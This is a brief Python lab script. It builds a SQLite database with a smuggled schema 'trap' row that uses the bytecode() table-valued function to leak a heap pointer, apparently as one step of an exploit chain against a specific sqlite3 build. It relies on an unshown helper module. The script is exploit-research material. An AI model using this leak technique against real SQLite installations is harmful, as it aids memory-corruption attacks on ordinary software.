#!/usr/bin/env python3
"""Lab test: heap pointer leak via bytecode() TVF inside the VACUUM-smuggled schema row."""
import sys, os, sqlite3, subprocess
import gen_two as GT
DB = sys.argv[1] if len(sys.argv) > 1 else "/tmp/xzone-write/leak_test.db"
CLI = "/tmp/xzone-write/sqlite3_354"
if os.path.exists(DB): os.remove(DB)
GT.make_table(DB, "ft", 3, CLI)
q = ("SELECT p4 FROM bytecode('SELECT rowid FROM ft') WHERE opcode='VOpen'")
GT.add_trap(DB, CLI, q)
print("built", DB)
